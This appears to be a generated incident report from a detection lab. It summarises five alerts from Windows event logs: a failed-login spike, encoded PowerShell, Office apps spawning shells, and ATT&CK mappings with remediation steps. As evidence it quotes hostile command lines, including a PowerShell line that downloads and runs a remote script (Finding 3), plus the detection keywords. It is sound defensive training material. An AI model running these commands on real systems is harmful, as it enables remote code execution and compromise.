# Mini SOC Detection Lab Incident Report

## Executive Summary
- Source file analyzed: `windows_events.jsonl`
- Total findings: **5**
- High severity findings: **4**
- Medium severity findings: **1**

## Detection Summary
| Detection | Severity | Host | User | ATT&CK |
| --- | --- | --- | --- | --- |
| Repeated Failed Login Spike | medium | WS-001 | jsmith | T1110 Brute Force |
| Suspicious PowerShell Execution | high | WS-002 | CORP\mgarcia | T1059.001 Command and Scripting Interpreter: PowerShell |
| Suspicious PowerShell Execution | high | WS-002 | CORP\mgarcia | T1059.001 Command and Scripting Interpreter: PowerShell |
| Unusual Parent-Child Process Behavior | high | WS-003 | CORP\alee | T1059 Command and Scripting Interpreter |
| Unusual Parent-Child Process Behavior | high | WS-004 | CORP\bjones | T1059 Command and Scripting Interpreter |

## Detailed Findings
### Finding 1: Repeated Failed Login Spike
- Severity: **medium**
- Timestamp: `2026-04-21T09:04:23Z`
- Host: `WS-001`
- User: `jsmith`
- Source: `203.0.113.10`
- ATT&CK: `T1110` - Brute Force
- Summary: 5 failed logons observed for user jsmith from source 203.0.113.10 within 10 minutes.
- Evidence: `Window 2026-04-21T09:00:02Z to 2026-04-21T09:04:23Z; event_id=4625; host=WS-001`

### Finding 2: Suspicious PowerShell Execution
- Severity: **high**
- Timestamp: `2026-04-21T09:15:30Z`
- Host: `WS-002`
- User: `CORP\mgarcia`
- Source: `explorer.exe`
- ATT&CK: `T1059.001` - Command and Scripting Interpreter: PowerShell
- Summary: PowerShell execution on WS-002 matched suspicious terms: -enc, -encodedcommand.
- Evidence: `powershell.exe -NoP -EncodedCommand SQBFAFgA`

### Finding 3: Suspicious PowerShell Execution
- Severity: **high**
- Timestamp: `2026-04-21T09:16:44Z`
- Host: `WS-002`
- User: `CORP\mgarcia`
- Source: `explorer.exe`
- ATT&CK: `T1059.001` - Command and Scripting Interpreter: PowerShell
- Summary: PowerShell execution on WS-002 matched suspicious terms: downloadstring, iex, -windowstyle hidden.
- Evidence: `powershell.exe -WindowStyle Hidden IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.20/p.ps1')`

### Finding 4: Unusual Parent-Child Process Behavior
- Severity: **high**
- Timestamp: `2026-04-21T09:20:55Z`
- Host: `WS-003`
- User: `CORP\alee`
- Source: `winword.exe`
- ATT&CK: `T1059` - Command and Scripting Interpreter
- Summary: Suspicious process chain observed on WS-003: winword.exe spawned powershell.exe.
- Evidence: `powershell.exe -ExecutionPolicy Bypass -File .\invoice.ps1`

### Finding 5: Unusual Parent-Child Process Behavior
- Severity: **high**
- Timestamp: `2026-04-21T09:23:09Z`
- Host: `WS-004`
- User: `CORP\bjones`
- Source: `outlook.exe`
- ATT&CK: `T1059` - Command and Scripting Interpreter
- Summary: Suspicious process chain observed on WS-004: outlook.exe spawned cmd.exe.
- Evidence: `cmd.exe /c whoami`

## Analyst Assessment
- Failed login activity suggests password spraying or repeated authentication abuse.
- PowerShell findings indicate possible script-based execution or payload retrieval.
- Parent-child anomalies align with common phishing and macro-driven execution paths.

## Recommended Next Steps
1. Validate whether the source IPs are known or expected.
2. Review endpoint telemetry for the hosts that executed suspicious PowerShell commands.
3. Investigate whether Office-driven command execution was tied to a user-opened document or email attachment.
4. Reset impacted credentials and review recent successful logons where appropriate.
